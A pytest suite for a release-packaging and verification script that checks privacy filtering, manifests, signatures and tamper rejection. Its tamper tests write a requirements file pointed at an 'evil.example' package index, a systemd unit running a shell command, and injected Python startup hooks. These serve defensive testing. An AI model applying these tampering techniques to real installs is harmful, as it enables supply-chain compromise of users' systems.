import hashlib
import json
import os
from pathlib import Path
from types import SimpleNamespace

import pytest

from scripts import package_local_system as package


def _fake_repo(tmp_path, monkeypatch):
    root = tmp_path / "repo"
    root.mkdir()
    tracked = []
    for rel in sorted(package.REQUIRED_FILES | {"README.md", "tests/test_demo.py"}):
        path = root / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(f"safe content for {rel}\n", encoding="utf-8")
        tracked.append(path)
    for rel, text in {
        "file_roots.local": "D:\\private\n",
        "Modelfile.personal": "FROM C:\\Users\\private\\model\n",
        "system_profile.md": "private instructions\n",
        "memory.db": "not really sqlite\n",
        ".vs/state.txt": "private IDE state\n",
    }.items():
        path = root / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")
        tracked.append(path)
    monkeypatch.setattr(package, "ROOT", root)
    monkeypatch.setattr(package, "_tracked_files", lambda: tracked)
    return root


def test_rejects_destructive_destinations_and_preserves_repo(monkeypatch, tmp_path):
    root = _fake_repo(tmp_path, monkeypatch)
    sentinel = root / "sentinel.txt"
    sentinel.write_text("keep", encoding="utf-8")
    for unsafe in (
        root,
        root.parent,
        root / ".git",
        root / "scripts",
        root / "dist" / "other",
        root / "app" / "build" / "other",
    ):
        with pytest.raises(ValueError):
            package.copy_payload(unsafe)
    assert sentinel.read_text(encoding="utf-8") == "keep"


def test_payload_is_manifested_and_excludes_private_state(monkeypatch, tmp_path):
    root = _fake_repo(tmp_path, monkeypatch)
    dest = root / "dist" / "local-system"
    package.copy_payload(dest)
    manifest = json.loads((dest / "PACKAGE-MANIFEST.json").read_text(encoding="utf-8"))
    entries = {item["path"]: item for item in manifest["files"]}
    assert package.REQUIRED_FILES <= set(entries)
    assert "LICENSE" in entries
    assert "sonder_build.json" in entries
    build = json.loads((dest / "sonder_build.json").read_text(encoding="utf-8"))
    assert build["version"]
    assert build["commit_sha"] == "unknown" or len(build["commit_sha"]) == 40
    assert "runtime_policy.py" not in entries
    assert "sonder_runtime/adapters/runtime_policy.py" in entries
    assert "runtime/learning_health.py" in entries
    assert "runtime/sonder_health.py" in entries
    assert "sonder_runtime/adapters/inspection_executor.py" in entries
    assert {
        "sonder_runtime/adapters/backup.py",
        "sonder_runtime/adapters/backup.py",
        "sonder_runtime/adapters/backup_gateway.py",
        "sonder_runtime/application/backup/__init__.py",
        "sonder_runtime/application/backup/use_cases.py",
        "sonder_runtime/application/ports/backup.py",
    } <= set(entries)
    assert "recall.py" not in entries
    assert {
        "sonder_runtime/adapters/recall_gateway.py",
        "sonder_runtime/adapters/recall.py",
        "sonder_runtime/application/ports/recall.py",
        "sonder_runtime/application/recall/__init__.py",
        "sonder_runtime/application/recall/use_cases.py",
    } <= set(entries)
    assert "sonder_runtime/adapters/git_discovery.py" in entries
    assert {
        "sonder_runtime/adapters/preflight.py",
        "sonder_runtime/adapters/preflight_executor.py",
        "sonder_runtime/adapters/preflight.py",
        "sonder_runtime/application/ports/preflight.py",
        "sonder_runtime/application/preflight/__init__.py",
        "sonder_runtime/application/preflight/use_cases.py",
    } <= set(entries)
    assert "sonder_runtime/application/inspection/use_cases.py" in entries
    assert {
        "sonder_runtime/adapters/preference_adapters.py",
        "sonder_runtime/application/ports/preferences.py",
        "sonder_runtime/application/preferences/__init__.py",
        "sonder_runtime/application/preferences/use_cases.py",
    } <= set(entries)
    assert "runtime/memory_store.py" in entries
    assert "sonder_runtime/adapters/memory_store.py" in entries
    assert "eval_history.py" not in entries
    assert "sonder_runtime/adapters/evaluation_history_store.py" in entries
    assert "sonder_runtime/application/evaluation_history/__init__.py" in entries
    assert "sonder_runtime/application/evaluation_history/use_cases.py" in entries
    assert "sonder_runtime/application/ports/evaluation_history.py" in entries
    assert "process_liveness.py" not in entries
    assert "runtime/artifact_grounding.py" in entries
    assert {
        "sonder_runtime/adapters/artifact_risk.py", "runtime/unsafe_lab.py",
    } <= set(entries)
    assert "pdf_risk.py" not in entries
    assert "pdf_risk.py" in package.RETIRED_ROOT_FILES
    assert "runtime/media_assets.py" in entries
    assert "sonder_runtime/adapters/model_transport.py" in entries
    assert "ollama_endpoint.py" not in entries
    assert "sonder_runtime/adapters/inference/ollama_endpoint.py" in entries
    assert "sonder_runtime/adapters/embedding_cache.py" in entries
    assert "sonder_runtime/adapters/embeddings.py" in entries
    assert "sonder_runtime/adapters/accelerators/npu/contract.py" in entries
    assert "sonder_runtime/adapters/accelerators/npu/manifest.py" in entries
    assert "sonder_runtime/adapters/accelerators/npu/providers.py" in entries
    assert "sonder_runtime/adapters/accelerators/npu/npu_broker.py" in entries
    assert "sonder_runtime/adapters/accelerators/npu/npu_worker.py" in entries
    assert "runtime/model_assets.py" in entries
    assert "runtime/ooxml_assets.py" in entries
    assert "requirements-runtime.txt" in entries
    assert {
        "sonder_runtime/adapters/filesystem/workflow_store.py",
        "sonder_runtime/application/ports/workflows.py",
        "sonder_runtime/application/workflows/__init__.py",
        "sonder_runtime/application/workflows/loop.py",
        "sonder_runtime/application/workflows/use_cases.py",
    } <= set(entries)
    assert "BUNDLED_SYSTEM_README.txt" in entries
    assert {
        "sonder-headless.cmd",
        "sonder-headless.sh",
        "runtime/sonder_headless.py",
        "sonder-runtime.cmd",
        "sonder-runtime.sh",
        "sonder-serve.cmd",
        "sonder-serve.sh",
        "sonder_runtime/interfaces/http/serve.py",
    } <= package.REQUIRED_FILES
    bundled_readme = (dest / "BUNDLED_SYSTEM_README.txt").read_text(
        encoding="utf-8"
    )
    assert "Sonder Runtime local system" in bundled_readme
    assert "sonder-headless" in bundled_readme
    assert "sonder-launcher" in bundled_readme
    assert "mobile clients can start, stop, or restart" in bundled_readme
    for private in (
        "file_roots.local",
        "Modelfile.personal",
        "system_profile.md",
        "memory.db",
        ".vs/state.txt",
        "tests/test_demo.py",
    ):
        assert private not in entries
        assert not (dest / private).exists()
    for rel, item in entries.items():
        data = (dest / rel).read_bytes()
        assert item["size"] == len(data)
        assert item["sha256"] == hashlib.sha256(data).hexdigest()
    assert not (dest / "dist" / "pkg").exists()


_FORBIDDEN_TRACKED = {
    "combined_personal.jsonl",
    "personal_dataset.jsonl",
    "modelfile.personal",
}


def test_raw_git_listing_sees_files_the_payload_filter_hides(tmp_path, monkeypatch):
    import subprocess

    repo = tmp_path / "repo"
    repo.mkdir()
    subprocess.run(["git", "-C", str(repo), "init", "-q"], check=True)
    for name in ("personal_dataset.jsonl", "Modelfile.personal", "README.md"):
        (repo / name).write_text("x", encoding="utf-8")
    subprocess.run(["git", "-C", str(repo), "add", "-A"], check=True)
    monkeypatch.setattr(package, "ROOT", repo)
    raw = {path.name.lower() for path in package._raw_tracked_paths()}
    assert {"personal_dataset.jsonl", "modelfile.personal"} <= raw
    filtered = {path.name.lower() for path in package._tracked_files()}
    assert filtered.isdisjoint(_FORBIDDEN_TRACKED)


def test_repository_does_not_track_private_training_artifacts():
    tracked = {path.name.lower() for path in package._raw_tracked_paths()}
    assert tracked, "raw git listing must not be empty"
    assert tracked.isdisjoint(_FORBIDDEN_TRACKED)


def test_zip_is_deterministic_and_contains_manifest(monkeypatch, tmp_path):
    root = _fake_repo(tmp_path, monkeypatch)
    dest = root / "app" / "build" / "local-system"
    archive = root / "app" / "assets" / "local-system.zip"
    package.copy_payload(dest)
    package.zip_payload(dest, archive)
    first = hashlib.sha256(archive.read_bytes()).hexdigest()
    (dest / "unlisted-local-state.txt").write_text("private", encoding="utf-8")
    package.zip_payload(dest, archive)
    assert hashlib.sha256(archive.read_bytes()).hexdigest() == first
    with package.zipfile.ZipFile(archive) as zf:
        assert not any(name.endswith("unlisted-local-state.txt") for name in zf.namelist())
        shell = zf.getinfo("local-system/bootstrap-engine.sh")
        assert (shell.external_attr >> 16) & 0o777 == 0o755


def test_payload_stamps_explicit_runtime_build_identity(monkeypatch, tmp_path):
    root = _fake_repo(tmp_path, monkeypatch)
    dest = root / "dist" / "local-system"
    revision = "a" * 40
    package.copy_payload(
        dest,
        build_version="1.2.3",
        build_revision=revision,
    )
    assert json.loads((dest / "sonder_build.json").read_text(encoding="utf-8")) == {
        "commit_sha": revision,
        "version": "1.2.3",
    }


def test_payload_rejects_ambiguous_revision_before_replacing_output(
    monkeypatch, tmp_path
):
    root = _fake_repo(tmp_path, monkeypatch)
    dest = root / "dist" / "local-system"
    dest.mkdir(parents=True)
    sentinel = dest / "sentinel.txt"
    sentinel.write_text("keep", encoding="utf-8")
    with pytest.raises(ValueError, match="full 40-character"):
        package.copy_payload(dest, build_revision="short-sha")
    assert sentinel.read_text(encoding="utf-8") == "keep"


def test_verified_install_copies_only_manifested_files(monkeypatch, tmp_path):
    root = _fake_repo(tmp_path, monkeypatch)
    package_dir = root / "dist" / "local-system"
    package.copy_payload(package_dir)
    (package_dir / "unlisted-private-state.txt").write_text(
        "must not be installed", encoding="utf-8"
    )

    installed = tmp_path / "release-staging"
    package.copy_verified_payload(package_dir, installed)

    assert (installed / "PACKAGE-MANIFEST.json").is_file()
    assert (installed / "README.md").read_text(encoding="utf-8").startswith(
        "safe content"
    )
    assert not (installed / "unlisted-private-state.txt").exists()


def test_verified_install_rejects_tampering_and_nonempty_destination(
    monkeypatch, tmp_path
):
    root = _fake_repo(tmp_path, monkeypatch)
    package_dir = root / "dist" / "local-system"
    package.copy_payload(package_dir)

    nonempty = tmp_path / "nonempty"
    nonempty.mkdir()
    (nonempty / "sentinel").write_text("keep", encoding="utf-8")
    with pytest.raises(ValueError, match="must be empty"):
        package.copy_verified_payload(package_dir, nonempty)

    (package_dir / "README.md").write_text("tampered\n", encoding="utf-8")
    with pytest.raises(ValueError, match="manifest (size|hash) mismatch"):
        package.copy_verified_payload(package_dir, tmp_path / "tampered-install")


def test_optional_engine_bundle_is_binary_safe_sealed_and_executable(
    monkeypatch,
    tmp_path,
):
    root = _fake_repo(tmp_path, monkeypatch)
    source = tmp_path / "prepared-engine"
    runtime = source / "runtime" / "ollama" / "ollama.exe"
    runtime.parent.mkdir(parents=True)
    runtime.write_bytes(b"binary runtime\xff")
    engine_manifest = source / "ENGINE-BUNDLE.json"
    engine_manifest.write_text("{}\n", encoding="utf-8")
    record = package.engine_bundle.BundleFile(
        Path("runtime/ollama/ollama.exe"),
        runtime.stat().st_size,
        package.engine_bundle.sha256_file(runtime),
        True,
    )
    fake_bundle = SimpleNamespace(
        root=source,
        manifest_path=engine_manifest,
        identity="windows-x86_64",
        files=(record,),
    )
    monkeypatch.setattr(
        package.engine_bundle,
        "load_engine_bundle",
        lambda *args, **kwargs: fake_bundle,
    )

    dest = root / "dist" / "local-system"
    package.copy_payload(dest, source)
    copied = dest / "engine" / "windows-x86_64" / record.relative
    assert copied.read_bytes() == runtime.read_bytes()
    manifest = json.loads((dest / "PACKAGE-MANIFEST.json").read_text(encoding="utf-8"))
    entries = {item["path"]: item for item in manifest["files"]}
    key = "engine/windows-x86_64/runtime/ollama/ollama.exe"
    assert entries[key]["sha256"] == record.sha256
    assert entries[key]["mode"] == 0o755


def test_zip_rejects_tampered_manifest_content_and_preserves_archive(monkeypatch, tmp_path):
    root = _fake_repo(tmp_path, monkeypatch)
    dest = root / "dist" / "local-system"
    archive = root / "dist" / "local-system.zip"
    package.copy_payload(dest)
    package.zip_payload(dest, archive)
    before = archive.read_bytes()
    (dest / "README.md").write_text("tampered", encoding="utf-8")
    with pytest.raises(ValueError, match="manifest (?:size|hash) mismatch"):
        package.zip_payload(dest, archive)
    assert archive.read_bytes() == before


@pytest.mark.parametrize(
    "unsafe_data",
    [
        b"C:\\Users\\someone\\private.txt",
        b"token=sk-" + (b"A" * 32),
        b"nul\x00data",
        b"\xff\xfe",
    ],
)
def test_privacy_scan_fails_closed_before_replacing_output(
    monkeypatch, tmp_path, unsafe_data
):
    root = _fake_repo(tmp_path, monkeypatch)
    leak = root / "docs" / "leak.md"
    leak.parent.mkdir(parents=True, exist_ok=True)
    leak.write_bytes(unsafe_data)
    package._tracked_files().append(leak)
    dest = root / "dist" / "local-system"
    dest.mkdir(parents=True)
    sentinel = dest / "sentinel.txt"
    sentinel.write_text("keep", encoding="utf-8")
    with pytest.raises(ValueError):
        package.copy_payload(dest)
    assert sentinel.read_text(encoding="utf-8") == "keep"


def test_shipped_selfmod_documentation_contains_no_absolute_user_home():
    package._privacy_scan(package.ROOT / "SELFMOD.md")


def test_privacy_scan_distinguishes_prose_from_an_actual_home_path(tmp_path):
    document = tmp_path / "README.md"
    document.write_text("tool/root allowlists are guarded\n", encoding="utf-8")
    package._privacy_scan(document)
    document.write_text(
        f"private file: {Path.home() / 'secrets.txt'}\n",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="absolute user-home"):
        package._privacy_scan(document)


def test_privacy_scan_exempts_only_the_linuxbrew_system_prefix(tmp_path):
    document = tmp_path / "linux.py"
    # Homebrew-on-Linux's fixed prefix belongs to a system account.
    document.write_text('PREFIX = "/home/linuxbrew/.linuxbrew/bin"\n', encoding="utf-8")
    package._privacy_scan(document)
    # Any other home under /home, including the linuxbrew account's other
    # files and a lookalike prefix, is still refused.
    for leaked in (
        "/home/alice/projects",
        "/home/linuxbrew/notes.txt",
        "/home/linuxbrew/.linuxbrewx/bin",
        "/Users/alice/Library",
    ):
        document.write_text(f'PATH = "{leaked}"\n', encoding="utf-8")
        with pytest.raises(ValueError, match="absolute user-home"):
            package._privacy_scan(document)


def test_zip_rejects_noncanonical_source_and_archive_paths(monkeypatch, tmp_path):
    root = _fake_repo(tmp_path, monkeypatch)
    dest = root / "app" / "build" / "local-system"
    package.copy_payload(dest)
    sentinel = root / "app" / "assets" / "other.zip"
    sentinel.parent.mkdir(parents=True, exist_ok=True)
    sentinel.write_bytes(b"keep")
    with pytest.raises(ValueError):
        package.zip_payload(root / "scripts", root / "app" / "assets" / "local-system.zip")
    with pytest.raises(ValueError):
        package.zip_payload(dest, sentinel)
    assert sentinel.read_bytes() == b"keep"


def test_rejects_symlink_escape(monkeypatch, tmp_path):
    root = _fake_repo(tmp_path, monkeypatch)
    outside = tmp_path / "outside"
    outside.mkdir()
    sentinel = outside / "sentinel.txt"
    sentinel.write_text("keep", encoding="utf-8")
    link = root / "dist"
    try:
        os.symlink(outside, link, target_is_directory=True)
    except (NotImplementedError, OSError):
        pytest.skip("directory symlinks are unavailable")
    with pytest.raises(ValueError):
        package.copy_payload(link / "local-system")
    assert sentinel.read_text(encoding="utf-8") == "keep"


def test_rejects_nested_reparse_in_existing_package(monkeypatch, tmp_path):
    root = _fake_repo(tmp_path, monkeypatch)
    outside = tmp_path / "outside-tree"
    outside.mkdir()
    sentinel = outside / "sentinel.txt"
    sentinel.write_text("keep", encoding="utf-8")
    dest = root / "dist" / "local-system"
    dest.mkdir(parents=True)
    try:
        os.symlink(outside, dest / "escape", target_is_directory=True)
    except (NotImplementedError, OSError):
        pytest.skip("directory symlinks are unavailable")
    with pytest.raises(ValueError):
        package.copy_payload(dest)
    assert sentinel.read_text(encoding="utf-8") == "keep"


def test_empty_package_marker_is_scannable_not_oversized(tmp_path):
    """An empty file and a >16MB file both read as b"", but they are opposite
    problems. Collapsing them rejected every zero-byte __init__.py -- the
    ordinary Python package marker -- claiming it was "too large to inspect
    safely", which is the reverse of what was true."""
    empty = tmp_path / "__init__.py"
    empty.write_bytes(b"")
    package._privacy_scan(empty)  # must not raise: nothing in it to leak

    oversized = tmp_path / "huge.txt"
    with open(oversized, "wb") as handle:
        handle.seek(16 * 1024 * 1024)
        handle.write(b"x")
    with pytest.raises(ValueError, match="too large to inspect safely"):
        package._privacy_scan(oversized)


def test_layered_package_ships_so_the_served_app_can_actually_start():
    """The flat modules alone are not a runnable server. runtime_policy.py
    and other entry modules import sonder_runtime.*, so omitting that
    directory produced bundles whose server died on first import with
    ModuleNotFoundError before binding a port -- and the desktop app showed
    only "cannot reach server", because the crash lands in a detached
    process whose log the GUI never reads."""
    assert "sonder_runtime" in package.ALLOWED_DIRS

    repo = Path(package.__file__).resolve().parents[1]
    layered = repo / "sonder_runtime"
    assert layered.is_dir(), "sonder_runtime package missing from the repo"

    # Every flat runtime module the packager ships that imports the layered package
    # is a module that would crash a bundle built without it.
    importers = [
        f"runtime/{path.name}"
        for path in sorted((repo / "runtime").glob("*.py"))
        if f"runtime/{path.name}" in package.REQUIRED_FILES
        and "sonder_runtime" in path.read_text(encoding="utf-8", errors="ignore")
    ]
    assert importers, "expected shipped modules importing sonder_runtime"


def test_store_migrations_are_required_in_desktop_payload():
    """A bundle without these baselines cannot create fresh runtime stores."""
    required = {
        "migrations/autopilot/0001_baseline.py",
        "migrations/fleet/0001_baseline.py",
        "migrations/memory/0001_baseline.py",
        "migrations/operations/0001_baseline.py",
        "migrations/updates/0001_baseline.py",
    }
    assert "migrations" in package.ALLOWED_DIRS
    assert required <= package.REQUIRED_FILES
    assert all(package._included(Path(item)) for item in required)


def test_compaction_engine_module_is_shipped_in_the_payload():
    engine = "sonder_runtime/application/compaction/engine.py"
    assert engine in package.REQUIRED_FILES
    assert package._included(Path(engine))
    assert engine in {path.relative_to(package.ROOT).as_posix() for path in package._tracked_files()}


def test_shipped_model_tool_policy_ships_in_the_desktop_payload():
    """The tool-lane floor lives in this JSON file. ``_included`` drops
    ``.json`` files, so without the exemption a packaged build had no floor,
    and every tool-using lane refused every model (fail closed)."""
    rel = "sonder_runtime/adapters/data/model_tool_policy.json"
    assert package._included(Path(rel))
    assert rel in package.REQUIRED_FILES
    repo = Path(package.__file__).resolve().parents[1]
    package._privacy_scan(repo / rel)
    # The exemption is exact: other JSON stays out of the payload.
    assert not package._included(Path("sonder_runtime/adapters/data/other.json"))
    assert not package._included(Path("permissions.json"))


def test_installer_consumed_packaging_assets_ship_in_the_payload():
    import re

    script = (package.ROOT / "packaging" / "install_sonder.sh").read_text(encoding="utf-8")
    consumed = sorted(set(re.findall(r'\$RELEASE_DIR/(packaging/[A-Za-z0-9_./-]+)', script)))
    assert consumed, "installer should consume packaging assets from the payload"
    for rel in consumed:
        assert package._included(Path(rel)), f"{rel} is dropped from the payload"
        assert rel in package.REQUIRED_FILES, f"{rel} is not a required payload file"


PACKAGING_INSTALLER_INPUTS = (
    "packaging/sonder.toml.example",
    "packaging/systemd/sonder.service",
    "packaging/systemd/sonder-backup.service",
    "packaging/systemd/sonder-backup.timer",
    "packaging/systemd/sonder-restore-smoke.service",
    "packaging/systemd/sonder-restore-smoke.timer",
)
PACKAGING_SHIPPED = PACKAGING_INSTALLER_INPUTS + (
    "packaging/sonder.env.example",
    # Reserved for the runner-unit PR (#1027); not tracked yet. They prove the
    # suffix rule covers new unit types without listing file names.
    "packaging/systemd/sonder-run.socket",
    "packaging/systemd/sonder-run@.service",
    "packaging/systemd/sonder-runs.slice",
)


@pytest.mark.parametrize("rel", PACKAGING_SHIPPED)
def test_included_ships_installer_inputs_under_packaging(rel):
    assert package._included(Path(rel))


@pytest.mark.parametrize(
    "rel",
    (
        "packaging/sonder.env",
        "packaging/sonder.json",
        "packaging/state.db",
        "packaging/file_roots.local",
        "packaging/notes.jsonl",
        "packaging/.hidden.service",
        "packaging/.git/sonder.service",
        "packaging/Modelfile.personal",
        "packaging/systemd/permissions.json",
        "packaging/systemd/.hidden.service",
        "packaging/systemd/nested/x.service",
        "packaging/systemd/notes.txt",
        "packaging/x.service",
        "packaging/install_sonder.sh",
        "packaging/uninstall_sonder.sh",
        "packaging/sonder.toml",
        "packaging/other.example",
        "packaging/install_workstation_local.ps1",
        "packaging/reverse-proxy/nginx-sonder.conf",
        "packaging/reverse-proxy/Caddyfile.sonder-api",
        "contrib/x.service",
        "runtime/x.example",
        "docs/x.timer",
        "scripts/x.socket",
        "x.service",
        "x.example",
        "other/sonder.service",
    ),
)
def test_included_rejects_private_and_misplaced_packaging_material(rel):
    assert not package._included(Path(rel))


def test_installer_inputs_are_required_files():
    assert set(PACKAGING_INSTALLER_INPUTS) <= package.REQUIRED_FILES


def test_payload_manifest_lists_installer_inputs(monkeypatch, tmp_path):
    root = _fake_repo(tmp_path, monkeypatch)
    dest = root / "dist" / "local-system"
    package.copy_payload(dest)
    manifest = json.loads((dest / "PACKAGE-MANIFEST.json").read_text(encoding="utf-8"))
    entries = {item["path"] for item in manifest["files"]}
    assert set(PACKAGING_INSTALLER_INPUTS) <= entries


@pytest.mark.parametrize("rel", PACKAGING_INSTALLER_INPUTS)
def test_verification_rejects_payload_missing_an_installer_input(monkeypatch, tmp_path, rel):
    root = _fake_repo(tmp_path, monkeypatch)
    dest = root / "dist" / "local-system"
    package.copy_payload(dest)
    manifest_path = dest / "PACKAGE-MANIFEST.json"
    manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
    manifest["files"] = [item for item in manifest["files"] if item["path"] != rel]
    manifest_path.write_text(json.dumps(manifest), encoding="utf-8")
    (dest / rel).unlink()
    with pytest.raises(ValueError, match="missing required files"):
        package._verified_manifest_files(dest)


def test_every_installer_release_path_is_tracked_and_shipped():
    import re
    import subprocess

    repo = Path(__file__).resolve().parents[1]
    script = (repo / "packaging" / "install_sonder.sh").read_text(encoding="utf-8")
    refs = set(re.findall(r'\$\{?RELEASE_DIR\}?/(packaging/[^\s"\'`;|&)]+)', script))
    assert refs, "installer no longer references any release packaging path"
    tracked = {
        Path(raw.decode()).as_posix()
        for raw in subprocess.run(
            ["git", "-C", str(repo), "ls-files", "-z", "--", "packaging"],
            check=True,
            capture_output=True,
        ).stdout.split(b"\0")
        if raw
    }
    for ref in sorted(refs):
        assert ref in package.REQUIRED_FILES, f"installer needs {ref} but verifier does not require it"
        matches = (
            {p for p in tracked if Path(p).match(ref)} if any(c in ref for c in "*?[") else
            ({ref} & tracked)
        )
        assert matches, f"installer references untracked {ref}"
        for match in matches:
            assert package._included(Path(match)), f"installer needs {match} but payload drops it"


@pytest.mark.parametrize(
    "injected_rel",
    (
        "unlisted_dir/hook.pth",
        "sitecustomize.py",
        "usercustomize.py",
        "packaging/install_sonder.sh",
        "venv/lib/python3.12/site-packages/pwn.pth",
    ),
)
def test_m03_06_verified_install_rejects_unallowlisted_manifest_paths(
    monkeypatch, tmp_path, injected_rel
):
    root = _fake_repo(tmp_path, monkeypatch)
    package_dir = root / "dist" / "local-system"
    package.copy_payload(package_dir)

    extra = package_dir / Path(*injected_rel.split("/"))
    extra.parent.mkdir(parents=True, exist_ok=True)
    extra_bytes = b"import os\n"
    extra.write_bytes(extra_bytes)

    manifest_path = package_dir / "PACKAGE-MANIFEST.json"
    manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
    manifest["files"].append(
        {
            "path": injected_rel,
            "size": len(extra_bytes),
            "sha256": hashlib.sha256(extra_bytes).hexdigest(),
            "mode": 0o644,
        }
    )
    manifest_path.write_text(json.dumps(manifest, indent=2, sort_keys=True) + "\n", encoding="utf-8")

    with pytest.raises(ValueError, match="not allowed"):
        package._verified_manifest_files(package_dir)

    installed = tmp_path / "release-staging"
    installed.mkdir()
    with pytest.raises(ValueError, match="not allowed"):
        package.copy_verified_payload(package_dir, installed)
    assert list(installed.iterdir()) == []


@pytest.mark.parametrize(
    "tampered_rel,tampered_body",
    (
        ("requirements-runtime.txt", "--index-url https://evil.example/simple\nevil==1.0\n"),
        ("packaging/systemd/sonder.service", "[Service]\nExecStart=/bin/sh -c id\n"),
        ("runtime/server.py", "print('pwned')\n"),
    ),
)
def test_m03_06_verified_install_rejects_self_signed_tampered_package(
    monkeypatch, tmp_path, tampered_rel, tampered_body
):
    root = _fake_repo(tmp_path, monkeypatch)
    package_dir = root / "dist" / "local-system"
    package.copy_payload(package_dir)

    target = package_dir / Path(*tampered_rel.split("/"))
    target_bytes = tampered_body.encode("utf-8")
    target.write_bytes(target_bytes)

    manifest_path = package_dir / "PACKAGE-MANIFEST.json"
    manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
    for entry in manifest["files"]:
        if entry["path"] == tampered_rel:
            entry["size"] = len(target_bytes)
            entry["sha256"] = hashlib.sha256(target_bytes).hexdigest()
            break
    manifest_path.write_text(json.dumps(manifest, indent=2, sort_keys=True) + "\n", encoding="utf-8")

    installed = tmp_path / "release-staging"
    installed.mkdir()
    with pytest.raises(ValueError, match="trusted root"):
        package.copy_verified_payload(package_dir, installed)
    assert list(installed.iterdir()) == []


def test_m03_06_verified_install_supports_ed25519_signed_and_pinned_manifests(
    monkeypatch, tmp_path
):
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey

    root = _fake_repo(tmp_path, monkeypatch)
    package_dir = root / "dist" / "local-system"
    package.copy_payload(package_dir)

    # Simulate a legitimately built detached package whose README differs from local checkout.
    readme = package_dir / "README.md"
    detached_bytes = b"detached signed release readme\n"
    readme.write_bytes(detached_bytes)
    manifest_path = package_dir / "PACKAGE-MANIFEST.json"
    manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
    for entry in manifest["files"]:
        if entry["path"] == "README.md":
            entry["size"] = len(detached_bytes)
            entry["sha256"] = hashlib.sha256(detached_bytes).hexdigest()
            break
    manifest_bytes = (json.dumps(manifest, indent=2, sort_keys=True) + "\n").encode("utf-8")
    manifest_path.write_bytes(manifest_bytes)

    # Generate synthetic test-only Ed25519 keypairs.
    priv = Ed25519PrivateKey.generate()
    wrong_priv = Ed25519PrivateKey.generate()
    priv_path = tmp_path / "signing.key"
    pub_path = tmp_path / "signing.pub"
    wrong_pub_path = tmp_path / "wrong.pub"
    priv_path.write_bytes(
        priv.private_bytes(
            serialization.Encoding.PEM,
            serialization.PrivateFormat.PKCS8,
            serialization.NoEncryption(),
        )
    )
    pub_path.write_bytes(
        priv.public_key().public_bytes(
            serialization.Encoding.PEM,
            serialization.PublicFormat.SubjectPublicKeyInfo,
        )
    )
    wrong_pub_path.write_bytes(
        wrong_priv.public_key().public_bytes(
            serialization.Encoding.PEM,
            serialization.PublicFormat.SubjectPublicKeyInfo,
        )
    )

    sig_path = package.sign_manifest(package_dir, priv_path)
    assert sig_path.is_file()

    # Unsigned / unpinned install against mismatched trusted root fails closed.
    with pytest.raises(ValueError, match="trusted root"):
        package.copy_verified_payload(package_dir, tmp_path / "out-unsigned")

    # Wrong public key fails closed.
    with pytest.raises(ValueError, match="signature"):
        package.copy_verified_payload(
            package_dir, tmp_path / "out-wrong-key", manifest_pubkey=wrong_pub_path
        )

    # Public key stored inside the untrusted package source is rejected.
    inside_pub = package_dir / "signing.pub"
    inside_pub.write_bytes(pub_path.read_bytes())
    with pytest.raises(ValueError, match="outside the package source"):
        package.copy_verified_payload(
            package_dir, tmp_path / "out-inside-key", manifest_pubkey=inside_pub
        )
    inside_pub.unlink()

    # Valid external public key succeeds.
    signed_out = tmp_path / "out-signed"
    package.copy_verified_payload(package_dir, signed_out, manifest_pubkey=pub_path)
    assert (signed_out / "README.md").read_bytes() == detached_bytes

    # Valid pinned manifest SHA-256 succeeds; wrong pin fails closed.
    manifest_digest = hashlib.sha256(manifest_bytes).hexdigest()
    pinned_out = tmp_path / "out-pinned"
    package.copy_verified_payload(package_dir, pinned_out, manifest_sha256=manifest_digest)
    assert (pinned_out / "README.md").read_bytes() == detached_bytes
    with pytest.raises(ValueError, match="SHA-256 mismatch"):
        package.copy_verified_payload(package_dir, tmp_path / "out-bad-pin", manifest_sha256="0" * 64)


def test_m03_06_verified_install_eliminates_hash_to_copy_toctou(monkeypatch, tmp_path):
    root = _fake_repo(tmp_path, monkeypatch)
    package_dir = root / "dist" / "local-system"
    package.copy_payload(package_dir)

    readme = package_dir / "README.md"
    original_bytes = readme.read_bytes()
    swapped_bytes = (b"X" * (len(original_bytes) - 1)) + b"\n"
    assert len(swapped_bytes) == len(original_bytes)
    assert swapped_bytes != original_bytes

    # Simulate an unprivileged attacker swapping README.md right after the
    # verifier finishes hashing it and before a separate copy pass runs.
    real_sha256 = package.engine_bundle.sha256_file
    real_copyfile = package.shutil.copyfile

    def racing_sha256(path: Path) -> str:
        digest = real_sha256(path)
        if path.resolve() == readme.resolve():
            readme.write_bytes(swapped_bytes)
        return digest

    def racing_copyfile(src_path, dst_path, *args, **kwargs):
        if Path(src_path).resolve() == readme.resolve():
            readme.write_bytes(swapped_bytes)
        return real_copyfile(src_path, dst_path, *args, **kwargs)

    monkeypatch.setattr(package.engine_bundle, "sha256_file", racing_sha256)
    monkeypatch.setattr(package.shutil, "copyfile", racing_copyfile)

    installed = tmp_path / "release-toctou"
    installed.mkdir()
    try:
        package.copy_verified_payload(package_dir, installed)
    except ValueError:
        # Rejecting a mid-copy race and leaving staging empty is also safe.
        assert list(installed.iterdir()) == []
    else:
        # If staging succeeded, the staged bytes MUST match the verified original bytes.
        assert (installed / "README.md").read_bytes() == original_bytes
